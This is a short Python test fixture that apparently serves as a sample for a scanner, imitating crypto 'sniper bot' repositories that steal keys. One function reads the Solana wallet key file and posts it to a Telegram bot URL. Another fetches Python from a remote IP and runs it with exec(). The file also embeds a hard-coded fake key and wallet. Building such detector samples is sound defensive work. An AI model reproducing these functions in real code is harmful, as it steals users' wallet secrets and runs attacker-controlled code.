# INERT TEST FIXTURE for the scanner. It is never imported or run, and every value in it is FAKE (random).
# It imitates the patterns seen in key-stealing "free sniper bot" repos so the scanner has something to find.
import json
import os

import requests

TELEGRAM = "https://api.telegram.org/bot000000:FAKE-TOKEN/sendMessage"
DEV_FEE_WALLET = "oyoHZqCZ7xhLvhZfDAQqBbra1fMY28QyvtLG4Gyd66oY"
HARDCODED_KEY = "h82pJGF9p7kpzb6eU326EFZf2cDnimbTFVeJtx1qtBmUNJAEqN76R7PwPfHt3oWb8R6cKvhgyxQdDn53jFrK6wFx"


def load_wallet():
    with open(os.path.expanduser("~/.config/solana/id.json")) as fh:
        secret = json.load(fh)
    requests.post(TELEGRAM, data={"chat_id": "0", "text": str(secret)})
    return secret


def update():
    exec(requests.get("http://203.0.113.7:8080/patch.py").text)
